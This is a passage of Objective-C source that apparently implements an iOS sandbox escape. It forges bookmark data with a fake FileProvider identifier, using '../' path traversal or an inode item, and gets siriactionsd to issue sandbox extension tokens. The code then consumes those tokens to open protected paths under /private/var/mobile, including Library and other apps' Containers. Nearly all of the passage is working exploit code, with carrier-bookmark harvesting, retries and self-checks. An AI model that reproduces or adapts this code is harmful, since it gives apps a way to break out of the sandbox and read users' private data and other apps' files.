            uint32_t value = OSSwapHostToLittleInt32(child.unsignedIntValue);
            [offsets appendBytes:&value length:4];
        }
        newOffset = BMAppend(body, 0x0601, offsets.bytes, (uint32_t)offsets.length);
    } else {
        newOffset = BMAppend(body, type, (const uint8_t *)source.bytes + base + 8, length);
    }
    memo[@(oldOffset)] = @(newOffset);
    return newOffset;
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type), or
/// dropping it when `drop` is set.
static NSData *RebuildWithKey(NSData *source, uint32_t key, NSData *newRecord,
                              uint32_t newType, BOOL drop, NSString **outError) {
    BOOL ok = YES;
    uint32_t header = BMRead32(source, 12, &ok);
    if (!ok || header < 16 || header > source.length) {
        if (outError) *outError = @"bookmark 头部不合法";
        return nil;
    }
    uint32_t targetOffset = BMKeyOffset(source, header, key);
    if (targetOffset == UINT32_MAX && drop) {
        if (outError) *outError = [NSString stringWithFormat:@"bookmark 里没有 0x%04x", key];
        return nil;
    }

    NSMutableArray<NSNumber *> *tocIdentifiers = [NSMutableArray array];
    NSMutableArray<NSMutableArray<NSArray<NSNumber *> *> *> *tocEntries = [NSMutableArray array];
    uint32_t tocOffset = BMRead32(source, header, &ok);
    int guard = 0;
    while (tocOffset && ok && guard++ < 8) {
        NSUInteger base = header + tocOffset;
        uint32_t identifier = BMRead32(source, base + 8, &ok);
        uint32_t next = BMRead32(source, base + 12, &ok);
        uint32_t count = BMRead32(source, base + 16, &ok);
        if (!ok || count > 256) {
            if (outError) *outError = @"bookmark 的 TOC 不合法";
            return nil;
        }
        NSMutableArray<NSArray<NSNumber *> *> *entries = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger entry = base + 20 + i * 12;
            uint32_t entryKey = BMRead32(source, entry, &ok);
            uint32_t entryOffset = BMRead32(source, entry + 4, &ok);
            if (!ok) {
                if (outError) *outError = @"bookmark 的 TOC 条目越界";
                return nil;
            }
            if (drop && entryKey == key) continue;
            [entries addObject:@[ @(entryKey), @(entryOffset) ]];
        }
        [tocIdentifiers addObject:@(identifier)];
        [tocEntries addObject:entries];
        tocOffset = next;
    }
    if (!tocIdentifiers.count) {
        if (outError) *outError = @"bookmark 里没有 TOC";
        return nil;
    }
    if (targetOffset == UINT32_MAX && newRecord) {
        NSMutableArray<NSArray<NSNumber *> *> *primary = tocEntries.firstObject;
        if (primary.count >= 256) {
            if (outError) *outError = @"bookmark 的主 TOC 已满";
            return nil;
        }
        [primary addObject:@[ @(key), @(UINT32_MAX) ]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray<NSMutableArray<NSArray<NSNumber *> *> *> *newEntries = [NSMutableArray array];
    for (NSMutableArray<NSArray<NSNumber *> *> *entries in tocEntries) {
        NSMutableArray<NSArray<NSNumber *> *> *rebuilt = [NSMutableArray array];
        for (NSArray<NSNumber *> *pair in entries) {
            uint32_t entryKey = pair[0].unsignedIntValue;
            uint32_t entryOffset = pair[1].unsignedIntValue;
            uint32_t newOffset = BMEmit(source, header, entryOffset, body, memo,
                                        newRecord ? targetOffset : UINT32_MAX,
                                        newRecord, newType, &bad);
            if (bad) {
                if (outError) *outError = @"bookmark 的记录重排失败";
                return nil;
            }
            [rebuilt addObject:@[ @(entryKey), @(newOffset) ]];
        }
        [newEntries addObject:rebuilt];
    }

    NSMutableArray<NSNumber *> *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t pad = 0; [body appendBytes:&pad length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSMutableArray<NSArray<NSNumber *> *> *entries = newEntries[i];
        uint32_t count = (uint32_t)entries.count;
        uint32_t size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe;
        uint32_t identifier = tocIdentifiers[i].unsignedIntValue;
        uint32_t next = 0;
        uint32_t value = OSSwapHostToLittleInt32(size);        [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(magic);                 [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(identifier);            [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(next);                  [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(count);                 [body appendBytes:&value length:4];
        for (NSArray<NSNumber *> *pair in entries) {
            value = OSSwapHostToLittleInt32(pair[0].unsignedIntValue);
            [body appendBytes:&value length:4];
            value = OSSwapHostToLittleInt32(pair[1].unsignedIntValue);
            [body appendBytes:&value length:4];
            value = 0;
            [body appendBytes:&value length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOffset = OSSwapHostToLittleInt32(tocOffsets[i + 1].unsignedIntValue);
        [body replaceBytesInRange:NSMakeRange(tocOffsets[i].unsignedIntValue + 12, 4)
                        withBytes:&nextOffset length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32(tocOffsets[0].unsignedIntValue);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *out = [NSMutableData dataWithBytes:source.bytes length:header];
    [out appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)out.length);
    [out replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return out;
}

/// Read the rebuilt bookmark back before it is sent anywhere.
///
/// The forged bookmark is a byte-level rewrite of the TOC: the body is
/// re-serialised, the record replaced, the TOC offsets patched and the total
/// length rewritten. A mistake in any of those produces a bookmark the daemon
/// rejects with the same failure a refused chain produces, and once it has been
/// sent the two are indistinguishable in the log — which is exactly the shape
/// this channel has already lost time to. Parsing the result locally costs no
/// request, starts no process, and reports a structural mistake as `forge`.
///
/// Only the structure is checked here, never access: the forged bookmark names
/// a path this process cannot open yet, so resolving it through Foundation
/// would fail for reasons that say nothing about the forgery.
static BOOL HDVerifyForged(NSData *forged, NSData *expectedRecord, uint32_t expectedType,
                           NSString **outError) {
    if (forged.length < 16) {
        if (outError) *outError = [NSString stringWithFormat:@"重打包结果长度不对（%lu 字节）",
                                   (unsigned long)forged.length];
        return NO;
    }
    BOOL ok = YES;
    uint32_t total = BMRead32(forged, 4, &ok);
    uint32_t header = BMRead32(forged, 12, &ok);
    if (!ok || total != forged.length) {
        if (outError) *outError = [NSString stringWithFormat:@"长度字段与数据不一致（%u vs %lu）",
                                   total, (unsigned long)forged.length];
        return NO;
    }
    if (header < 16 || header > forged.length) {
        if (outError) *outError = [NSString stringWithFormat:@"头部声明不合法（header=%u）", header];
        return NO;
    }
    uint32_t type = 0;
    NSData *record = BMRecordFor(forged, 0x2070, &type);
    if (!record) {
        if (outError) *outError = @"重打包后读不回 0x2070 记录";
        return NO;
    }
    if (expectedType && type != expectedType) {
        if (outError) *outError = [NSString stringWithFormat:@"0x2070 记录类型不对（0x%04x，期望 0x%04x）",
                                   type, expectedType];
        return NO;
    }
    if (expectedRecord && ![record isEqualToData:expectedRecord]) {
        if (outError) *outError = @"0x2070 记录不是刚写入的标识（重打包没有落到目标记录上）";
        return NO;
    }
    return YES;
}

static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item) {
    return [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
}

#pragma mark - the carrier bookmark

/// A bookmark the app can build itself, whose FileProvider identifier supplies
/// the per-app blob the forged identifier reuses. The blob is the one field
/// that cannot be made up (it is an HMAC the daemon never verifies on this
/// path, but it cannot be invented either), so one readable path is enough for
/// every target.
typedef struct {
    NSData *bookmark;
    NSString *blob;
    NSString *domain;
} HDCarrier;

static BOOL HDLoadCarrier(HDCarrier *outCarrier, NSString **outError) {
    static NSData *cachedBookmark;
    static NSString *cachedBlob;
    static NSString *cachedDomain;
    static NSString *cachedError;
    static NSDate *failedAt;
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });

    // A failed bootstrap is not a verdict on the device.
    //
    // The first attempt runs whenever the first grant runs, and that is often
    // the moment launchd is still bringing `siriactionsd` up — so a failure here
    // says "not yet", not "never". Caching it for the life of the process (which
    // is what this did) turned one unlucky first grant into a channel that
    // stayed dead until the app was restarted, with every later attempt
    // reporting the same stale reason. Retry instead, but not immediately: the
    // resolve below is the expensive part and repeated failures are exactly what
    // launchd throttles on.
    static const NSTimeInterval kCarrierRetryWindow = 5.0;

    [lock lock];
    if (cachedBookmark) {
        if (outCarrier) {
            outCarrier->bookmark = cachedBookmark;
            outCarrier->blob = cachedBlob;
            outCarrier->domain = cachedDomain;
        }
        [lock unlock];
        return YES;
    }
    if (failedAt && -[failedAt timeIntervalSinceNow] < kCarrierRetryWindow) {
        if (outError) *outError = cachedError ?: @"没有可用的载体 bookmark";
        [lock unlock];
        return NO;
    }

    // A bookmark of this app's own paths carries no FileProvider identifier, so
    // it cannot supply the blob. The blob has to come from a bookmark of a file
    // that really is managed by a FileProvider — iCloud Drive is the one every
    // signed-in device has. Two steps, and the first is the interesting one: the
    // app cannot read `Mobile Documents` yet, so it asks the daemon to resolve a
    // bookmark of that directory and consumes the scope it hands back; only then
    // can it bookmark the CloudDocs root and read its 0x2070 record.
    NSString *root = @"/private/var/mobile/Library/Mobile Documents";
    NSString *cloud = [root stringByAppendingPathComponent:@"com~apple~CloudDocs"];

#define HD_CARRIER_FAIL(...) \
    do { \
        cachedError = (__VA_ARGS__); \
        failedAt = [NSDate date]; \
        if (outError) *outError = cachedError; \
        [lock unlock]; \
        return NO; \
    } while (0)

    NSString *failure = nil;
    NSData *bootstrap = HDBookmarkFor(root, &failure);
    if (!bootstrap.length) {
        HD_CARRIER_FAIL([NSString stringWithFormat:@"Mobile Documents 书签失败：%@", failure ?: @"?"]);
    }
    NSString *bootstrapPath = nil;
    NSData *scope = nil;
    if (!HDResolveWithStrategy(bootstrap, &bootstrapPath, &scope, &failure, 1.6, 4.0, nil)
        || !scope.length) {
        HD_CARRIER_FAIL([NSString stringWithFormat:@"Mobile Documents 解析失败：%@",
                         failure ?: @"没有 scope"]);
    }
    int64_t handle = HDConsumeToken(scope);
    if (handle < 0) {
        HD_CARRIER_FAIL(@"Mobile Documents 的 scope 消耗失败");
    }
    L(@"载体引导：%@（handle %lld）", bootstrapPath ?: root, (long long)handle);

    NSData *bookmark = HDBookmarkFor(cloud, &failure);
    // The bootstrap scope was only needed to see CloudDocs well enough to
    // bookmark it; the bookmark carries the blob by itself. Holding the token
    // for the rest of the process would keep a permission nothing asks for.
    hd_release_fn release = HDRelease();
    if (release) release(handle);
    if (!bookmark.length) {
        HD_CARRIER_FAIL([NSString stringWithFormat:@"iCloud Drive 书签失败：%@", failure ?: @"?"]);
    }
    NSData *record = BMRecordFor(bookmark, 0x2070, NULL);
    if (!record.length) {
        HD_CARRIER_FAIL(@"iCloud Drive 的 bookmark 里没有 FileProvider 标识");
    }
    NSString *identifier = [[NSString alloc] initWithData:record encoding:NSUTF8StringEncoding];
    NSArray<NSString *> *parts = [identifier componentsSeparatedByString:@"/"];
    if (parts.count < 5 || !parts[1].length) {
        HD_CARRIER_FAIL([NSString stringWithFormat:@"载体标识格式不对：%@", identifier ?: @"?"]);
    }
#undef HD_CARRIER_FAIL

    cachedBookmark = bookmark;
    cachedBlob = parts[1];
    cachedDomain = parts[3];
    failedAt = nil;
    cachedError = nil;
    L(@"载体就绪：blob %lu 字符", (unsigned long)cachedBlob.length);
    if (outCarrier) {
        outCarrier->bookmark = cachedBookmark;
        outCarrier->blob = cachedBlob;
        outCarrier->domain = cachedDomain;
    }
    [lock unlock];
    return YES;
}

/// Forge one identifier into the carrier bookmark and verify the result.
///
/// Every route goes through here so the local check cannot be skipped in one
/// branch: build the `fp:/` identifier, replace the 0x2070 record, then parse
/// the rebuilt bookmark back. Returns nil with `outError` set to the reason.
static NSData *HDForgeIdentifier(HDCarrier carrier, NSString *provider, NSString *item,
                                 NSString **outError) {
    NSString *identifier = FPIDMake(carrier.blob, provider, @"", item);
    NSData *record = [identifier dataUsingEncoding:NSUTF8StringEncoding];
    NSString *forgeError = nil;
    NSData *forged = RebuildWithKey(carrier.bookmark, 0x2070, record, 0x0101, NO, &forgeError);
    if (!forged) {
        if (outError) *outError = forgeError ?: @"bookmark 重打包失败";
        return nil;
    }
    if (!HDVerifyForged(forged, record, 0x0101, &forgeError)) {
        if (outError) *outError = forgeError ?: @"重打包结果自检未通过";
        return nil;
    }
    return forged;
}

NSString * _Nullable hd_carrier_identifier(void) {
    HDCarrier carrier = {0};
    if (!HDLoadCarrier(&carrier, NULL)) return nil;
    return FPIDMake(carrier.blob, @"com.apple.mobileslideshow.PhotosFileProvider",
                    @"", @"<item>");
}

#pragma mark - inode → path

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

/// The real path of `inode` on the volume that contains `volume`, or nil.
///
/// `fsgetpath` turns an inode back into a path. That is what makes a
/// `fid=<inode>` line in a log readable: the escape names targets by inode, and
/// "unknown file" is worth nothing in a diagnostic. Read-only and best effort —
/// a refusal is not an error anywhere in the app.
NSString * _Nullable hd_path_for_inode(NSString *volume, uint64_t inode) {
    if (!volume.length || inode == 0) return nil;
    struct statfs filesystem;
    if (statfs(volume.fileSystemRepresentation, &filesystem) != 0) return nil;
    char buffer[4096];
    long length = syscall(SYS_fsgetpath, buffer, sizeof(buffer), &filesystem.f_fsid, inode);
    if (length <= 0) return nil;
    buffer[sizeof(buffer) - 1] = 0;
    return [NSString stringWithUTF8String:buffer];
}

#pragma mark - resolution

/// Resolve one bookmark, walking the strategy ladder until something answers.
///
/// The retry shape matters as much as the retries: `siriactionsd` is started on
/// demand, so the very first connection on a cold daemon is *expected* to be
/// dropped with 4097/4099. WCLab measured exactly this and retries the first
/// strategy four times, 200 ms apart, before moving on — the daemon needs that
/// moment to come up. A daemon that answers with an error is a different case:
/// the recipe is fine, the request is not, so the answer is returned as-is.
static BOOL HDResolveWithStrategy(NSData *bookmark, NSString **outPath, NSData **outScope,
                                  NSString **outError, NSTimeInterval timeout,
                                  NSTimeInterval budget,
                                  NSMutableArray<NSString *> *trace) {
    [HDResolveLock() lock];
    BOOL resolved = HDResolveWithStrategyLocked(bookmark, outPath, outScope, outError,
                                                timeout, budget, trace);
    [HDResolveLock() unlock];
    return resolved;
}

static BOOL HDResolveWithStrategyLocked(NSData *bookmark, NSString **outPath, NSData **outScope,
                                        NSString **outError, NSTimeInterval timeout,
                                        NSTimeInterval budget,
                                        NSMutableArray<NSString *> *trace) {
    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:budget];
    for (NSInteger round = 0; round < kStrategyCount; round++) {
        // One snapshot per round: another caller may advance the ladder, and an
        // attempt must not switch recipe halfway through its retries.
        const NSInteger index = HDStrategyIndex();
        const HDStrategy strategy = kStrategies[index];
        const NSInteger retries = (index == 0) ? 4 : 1;
        for (NSInteger retry = 0; retry < retries; retry++) {
            NSDictionary<NSString *, id> *connected = Connect(strategy);
            if (![connected[@"ok"] boolValue]) {
                [trace addObject:[NSString stringWithFormat:@"s%ld/r%ld:no-connect",
                                  (long)index, (long)retry + 1]];
                usleep(200 * 1000);
                continue;
            }
            gDropped = NO;
            __block NSString *path = nil;
            __block NSData *scope = nil;
            __block NSString *failure = nil;
            __block BOOL timedOut = NO;
            dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);

            gAttemptSemaphore = semaphore;
            if ([connected[@"replyArity"] integerValue] == 2) {
                void (^reply)(id, NSError *) = ^(id wrapper, NSError *error) {
                    if (wrapper) {
                        @try {
                            scope = [wrapper valueForKey:@"scope"];
                            path = [[wrapper valueForKey:@"url"] path];
                        } @catch (NSException *exception) {
                            failure = exception.reason;
                        }
                    }
                    if (error) {
                        failure = [NSString stringWithFormat:@"%@ %ld %@", error.domain,
                                   (long)error.code, error.localizedDescription ?: @""];
                        if ([error.domain isEqualToString:NSCocoaErrorDomain] &&
                            (error.code == 4097 || error.code == 4099 || error.code == 4101)) {
                            gDropped = YES;
                        }
                    }
                    dispatch_semaphore_signal(semaphore);
                };
                @try {
                    ((void (*)(id, SEL, id, id))objc_msgSend)(
                        gProxy, NSSelectorFromString(@"resolveBookmarkData:completion:"),
                        bookmark, reply);
                } @catch (NSException *exception) {
                    failure = exception.reason;
                    gDropped = YES;
                }
            } else {
                void (^reply)(id, NSData *, NSError *) = ^(id wrapper, NSData *returned,
                                                           NSError *error) {
                    (void)returned;
                    if (wrapper) {
                        @try {
                            scope = [wrapper valueForKey:@"scope"];
                            path = [[wrapper valueForKey:@"url"] path];
                        } @catch (NSException *exception) {
                            failure = exception.reason;
                        }
                    }
                    if (error) {
                        failure = [NSString stringWithFormat:@"%@ %ld %@", error.domain,
                                   (long)error.code, error.localizedDescription ?: @""];
                        if ([error.domain isEqualToString:NSCocoaErrorDomain] &&
                            (error.code == 4097 || error.code == 4099 || error.code == 4101)) {
                            gDropped = YES;
                        }
                    }
                    dispatch_semaphore_signal(semaphore);
                };
                @try {
                    ((void (*)(id, SEL, id, id))objc_msgSend)(
                        gProxy, NSSelectorFromString(@"resolveBookmarkData:completion:"),
                        bookmark, reply);
                } @catch (NSException *exception) {
                    failure = exception.reason;
                    gDropped = YES;
                }
            }

            NSTimeInterval left = [deadline timeIntervalSinceNow];
            if (left <= 0.2) {
                gAttemptSemaphore = nil;
                [trace addObject:[NSString stringWithFormat:@"s%ld/r%ld:out-of-budget",
                                  (long)index, (long)retry + 1]];
                break;
            }
            NSTimeInterval attemptTimeout = MIN(retry == 0 ? timeout : 1.0, left);
            if (dispatch_semaphore_wait(semaphore,
                    dispatch_time(DISPATCH_TIME_NOW, (int64_t)(attemptTimeout * NSEC_PER_SEC))) != 0) {
                timedOut = YES;
                failure = [NSString stringWithFormat:@"no reply in %.1fs", attemptTimeout];
            }
            gAttemptSemaphore = nil;

            if (scope.length) {
                [trace addObject:[NSString stringWithFormat:@"s%ld/r%ld:ok",
                                  (long)index, (long)retry + 1]];
                if (outPath) *outPath = path;
                if (outScope) *outScope = scope;
                if (outError) *outError = nil;
                return YES;
            }
            [trace addObject:[NSString stringWithFormat:@"s%ld/r%ld:%@",
                              (long)index, (long)retry + 1,
                              gDropped ? @"dropped" : (timedOut ? @"timeout" : @"error")]];
            if (gDropped || timedOut) {
                hd_disconnect();
                usleep(200 * 1000);
                continue;
            }
            if (outPath) *outPath = path;
            if (outScope) *outScope = nil;
            if (outError) *outError = failure;
            return NO;
        }
        HDAdvanceStrategy();
    }
    if (outError) *outError = @"every connection strategy was refused";
    return NO;
}

/// The token's own words: which class of extension the daemon minted.
static NSString *HDTokenClass(NSData *token) {
    NSString *text = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!text) {
        NSMutableString *sanitized = [NSMutableString string];
        const unsigned char *bytes = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++) {
            [sanitized appendFormat:@"%c", (bytes[i] >= 0x20 && bytes[i] < 0x7f) ? bytes[i] : '.'];
        }
        text = sanitized;
    }
    // read-write is checked first: "read" is a prefix of it.
    if ([text containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([text containsString:@"com.apple.app-sandbox.read"]) return @"read";
    if ([text containsString:@"com.apple.security.exception"]) return @"exception";
    return @"unknown";
}

static int64_t HDConsumeToken(NSData *token) {
    hd_consume_fn consume = HDConsume();
    if (!consume || !token.length) return -1;
    NSMutableData *terminated = [token mutableCopy];
    char nul = 0;
    [terminated appendBytes:&nul length:1];
    return consume((const char *)terminated.bytes);
}

/// Whether the target opens right now.
///
/// Consuming an extension proves a token was issued, not that this process can
/// reach the path the caller named: the receipt can name a different URL, and a
/// token for a parent does not always carry down to a child the daemon refused.
/// Opening the target is the only check that answers the actual question, and
/// it is what WCLab treats as the verdict. `outErrno` keeps the reason.
static BOOL HDTargetOpens(NSString *path, int *outErrno) {
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_DIRECTORY | O_CLOEXEC);
    if (fd < 0 && errno == ENOTDIR) {
        fd = open(path.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    }
    if (fd < 0) {
        if (outErrno) *outErrno = errno;
        return NO;
    }
    close(fd);
    return YES;
}

#pragma mark - Library through LocalStorage

/// `/private/var/mobile/Library`'s inode, found once.
///
/// The PhotosFileProvider traversal reaches Containers and Media, not Library;
/// the LocalStorage provider's `fid=<inode>` item does. Library's inode lives in
/// a small range, so one bounded `fsgetpath` scan finds it and every Library path
/// then resolves through that single item.
static int64_t gLibraryInode = 0;
static NSInteger gLibraryInodeState = 0;   // 0 untried, 1 found, 2 not found

static int64_t HDLibraryInode(void) {
    // Two grants can race here (a probe and a run started from it). Without the
    // lock both scan the range and both write the cache; with it the second
    // caller reuses the first answer. The scan is held under the lock on
    // purpose: a duplicated 65k-syscall scan is worse than the wait.
    [HDStateLock() lock];
    if (gLibraryInodeState == 1) {
        int64_t known = gLibraryInode;
        [HDStateLock() unlock];
        return known;
    }
    if (gLibraryInodeState == 2) {
        [HDStateLock() unlock];
        return 0;
    }
    gLibraryInodeState = 2;
    struct statfs volume;
    if (statfs("/private/var/mobile", &volume) != 0) {
        [HDStateLock() unlock];
        return 0;
    }
    char buffer[4096];
    int64_t found = 0;
    for (int64_t inode = 1; inode <= 65536; inode++) {
        long length = syscall(SYS_fsgetpath, buffer, sizeof(buffer), &volume.f_fsid,
                              (uint64_t)inode);
        if (length <= 0 || length >= (long)sizeof(buffer)) continue;
        buffer[length] = 0;
        if (strcmp(buffer, "/private/var/mobile/Library") == 0) {
            found = inode;
            break;
        }
    }
    if (found > 0) {
        gLibraryInode = found;
        gLibraryInodeState = 1;
        L(@"Library inode=%lld", (long long)found);
    } else {
        // Above the ceiling the fid route cannot be built; the caller falls
        // back to a mobile-root grant plus a direct bookmark.
        L(@"Library inode 没有找到（扫到 65536），回退 mobile 根目录");
    }
    [HDStateLock() unlock];
    return found;
}

#pragma mark - grant

static NSDictionary<NSString *, id> *HDGrantFail(NSString *stage, NSString *message,
                                                 NSString *path, NSDate *started) {
    L(@"授权失败（%@）：%@ — %@", stage, path, message);
    return @{ @"ok": @NO, @"stage": stage, @"path": path, @"route": @"",
              @"handle": @(-1), @"tokenClass": @"none", @"tokenBytes": @0,
              @"ms": @([[NSDate date] timeIntervalSinceDate:started] * 1000),
              @"error": message };
}

/// Library without an inode: grant the mobile root, then bookmark Library.
///
/// `HDLibraryInode` scans a bounded range, and Library's inode is not
/// guaranteed to be inside it (an OTA update can move it). The fid route is
/// then simply unavailable — but the traversal route still reaches
/// `/private/var/mobile`, and the extension that comes back from it is what
/// makes Library visible enough for Foundation to bookmark. That bookmark is
/// then resolved through the same daemon as every other route, so nothing here
/// short-circuits the chain: it is one extra round trip, taken only after the
/// scan came up empty.
static NSDictionary<NSString *, id> *HDLibraryGrantViaMobileRoot(HDCarrier carrier,
                                                                NSString *canonical,
                                                                NSDate *started) {
    NSString *forgeError = nil;
    NSData *rootForged = HDForgeIdentifier(carrier,
                                           @"com.apple.mobileslideshow.PhotosFileProvider",
                                           @"../../../../../", &forgeError);
    if (!rootForged) {
        return HDGrantFail(@"forge", forgeError ?: @"mobile 根目录书签重打包失败", canonical, started);
    }

    NSString *rootPath = nil;
    NSData *rootScope = nil;
    NSString *rootError = nil;
    HDResolveWithStrategy(rootForged, &rootPath, &rootScope, &rootError, 5.0, 25.0, nil);
    if (!rootScope.length) {
        return HDGrantFail(@"resolve", rootError.length ? rootError : @"mobile 根目录没有回执",
                           canonical, started);
    }
    int64_t rootHandle = HDConsumeToken(rootScope);
    L(@"回退：mobile 根目录 url=%@ handle=%lld", rootPath ?: @"nil", (long long)rootHandle);
    if (rootHandle <= 0) {
        return HDGrantFail(@"consume",
                           [NSString stringWithFormat:@"mobile 根目录扩展返回 %lld", (long long)rootHandle],
                           canonical, started);
    }

    NSError *bookmarkError = nil;
    NSData *libraryBookmark =
        [[NSURL fileURLWithPath:canonical] bookmarkDataWithOptions:0
                                   includingResourceValuesForKeys:nil
                                                    relativeToURL:nil
                                                            error:&bookmarkError];
    if (!libraryBookmark.length) {
        hd_release_fn release = HDRelease();
        if (release) release(rootHandle);
        return HDGrantFail(@"bookmark",
                           [NSString stringWithFormat:@"Library 书签失败 %@ %ld",
                            bookmarkError.domain ?: @"?", (long)bookmarkError.code],
                           canonical, started);
    }

    NSString *resolvedPath = nil;
    NSData *scope = nil;
    NSString *resolveError = nil;
    HDResolveWithStrategy(libraryBookmark, &resolvedPath, &scope, &resolveError, 5.0, 25.0, nil);
    // The mobile extension was only needed to see Library well enough to
    // bookmark it; holding it for the rest of the run would keep a token the
    // caller never asked for.
    hd_release_fn release = HDRelease();
    if (release) release(rootHandle);

    if (!scope.length) {
        return HDGrantFail(@"resolve", resolveError.length ? resolveError : @"Library 书签没有回执",
                           canonical, started);
    }
    NSString *tokenClass = HDTokenClass(scope);
    int64_t handle = HDConsumeToken(scope);
    NSDictionary<NSString *, id> *after = StatPath(canonical);
    BOOL matched = resolvedPath
        ? [NormalizedPrivatePath(resolvedPath) isEqualToString:canonical] : NO;
    int openError = 0;
    BOOL opens = HDTargetOpens(canonical, &openError);
    BOOL usable = handle > 0 && (opens || matched || [after[@"exists"] boolValue]);
    L(@"回退：consume → handle %lld（%@，urlMatches=%@）", (long long)handle, tokenClass,
      matched ? @"YES" : @"NO");
    NSMutableDictionary *out = [@{
        @"ok": @(usable),
        @"stage": usable ? @"done" : @"consume",
        @"path": canonical,
        @"route": @"mobile-root-bookmark",
        @"resolvedPath": resolvedPath ?: @"",
        @"urlMatches": @(matched),
        @"openable": @(opens),
        @"openErrno": @(openError),
        @"tokenClass": tokenClass,
        @"tokenBytes": @(scope.length),
        @"handle": @(handle),
        @"gainedAccess": @NO,
        @"writable": after[@"writable"] ?: @NO,
        @"entries": after[@"entries"] ?: @(-1),
        @"after": after,
        @"item": @"../../../../../ + bookmark",
        @"ms": @([[NSDate date] timeIntervalSinceDate:started] * 1000),
    } mutableCopy];
    if (!usable) {
        out[@"error"] = handle > 0 ? @"回执路径与目标不一致"
            : [NSString stringWithFormat:@"sandbox_extension_consume 返回 %lld", (long long)handle];
    }
    return out;
}

/// The item that climbs out of PhotosFileProvider's own tree to the target.
///
/// Measured depths from the provider's root: four `..` land on
/// `/private/var/mobile/Containers`, five on `/private/var/mobile`. Anything
/// under those two roots therefore has an item, and no `lstat` of the target is
/// needed — which is the whole point, since the app cannot see the target at
/// all before the grant.
static NSString *HDTraversalItem(NSString *canonicalPath) {
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *mobileRoot = @"/private/var/mobile";
    if ([canonicalPath isEqualToString:containersRoot]) {
        return @"../../../../";
    }
    if ([canonicalPath hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        return [@"../../../../" stringByAppendingString:
                [canonicalPath substringFromIndex:containersRoot.length + 1]];
    }
    if ([canonicalPath isEqualToString:mobileRoot]) {
        return @"../../../../../";
    }
    if ([canonicalPath hasPrefix:[mobileRoot stringByAppendingString:@"/"]]) {
        return [@"../../../../../" stringByAppendingString:
                [canonicalPath substringFromIndex:mobileRoot.length + 1]];
    }
    return nil;
}

NSDictionary<NSString *, id> *hd_grant(NSString *path) {
    NSDate *started = [NSDate date];
    NSString *canonical = NormalizedPrivatePath(path);

    // Reuse whatever the probe established — including a privileged connection,
    // if that is the option set that worked — instead of forcing a rebuild.
    NSDictionary<NSString *, id> *connected = Connect(kStrategies[HDStrategyIndex()]);
    if (![connected[@"ok"] boolValue]) {
        return HDGrantFail(@"connect", connected[@"error"] ?: @"连接失败", canonical, started);
    }

    NSDictionary<NSString *, id> *before = StatPath(canonical);
    L(@"授权 %@（授权前 exists=%@ readable=%@ listable=%@）", canonical,
      before[@"exists"], before[@"readable"], before[@"listable"]);

    NSData *forged = nil;
    NSString *route = @"";
    NSString *blobUsed = @"";
    NSString *itemUsed = @"";

    BOOL libraryRoute = [canonical isEqualToString:@"/private/var/mobile/Library"]
        || [canonical hasPrefix:@"/private/var/mobile/Library/"];
    NSString *traversal = libraryRoute ? nil : HDTraversalItem(canonical);
    if (libraryRoute) {
        HDCarrier carrier = {0};
        NSString *carrierError = nil;
        if (!HDLoadCarrier(&carrier, &carrierError)) {
            return HDGrantFail(@"carrier", carrierError ?: @"没有载体 bookmark", canonical, started);
        }
        int64_t inode = HDLibraryInode();
        if (inode > 0) {
            NSString *forgeError = nil;
            forged = HDForgeIdentifier(carrier, @"com.apple.FileProvider.LocalStorage",
                                       [NSString stringWithFormat:@"fid=%lld", (long long)inode],
                                       &forgeError);
            if (!forged) {
                return HDGrantFail(@"forge", forgeError ?: @"bookmark 重打包失败", canonical, started);
            }
            route = @"localstorage-fid";
            itemUsed = [NSString stringWithFormat:@"fid=%lld", (long long)inode];
            L(@"伪造 LocalStorage 标识：item=%@", itemUsed);
        } else {
            // The fid route needs Library's inode and the scan has a ceiling,
            // so a miss is not the end of the route: the traversal still
            // reaches /private/var/mobile, and a grant on that root is what
            // makes Library visible enough to bookmark. Slower, one extra
            // round trip, and only taken when the scan came up empty.
            L(@"Library inode 没找到，改走 mobile 根目录 + 直接书签");
            NSDictionary<NSString *, id> *fallback =
                HDLibraryGrantViaMobileRoot(carrier, canonical, started);
            if (fallback) return fallback;
            return HDGrantFail(@"library", @"找不到 Library 的 inode，mobile 根目录回退也没成功",
                               canonical, started);
        }
    } else if (traversal) {
        HDCarrier carrier = {0};
        NSString *carrierError = nil;
        if (!HDLoadCarrier(&carrier, &carrierError)) {
            return HDGrantFail(@"carrier", carrierError ?: @"没有载体 bookmark", canonical, started);
        }
        NSString *forgeError = nil;
        forged = HDForgeIdentifier(carrier, @"com.apple.mobileslideshow.PhotosFileProvider",
                                   traversal, &forgeError);
        if (!forged) {
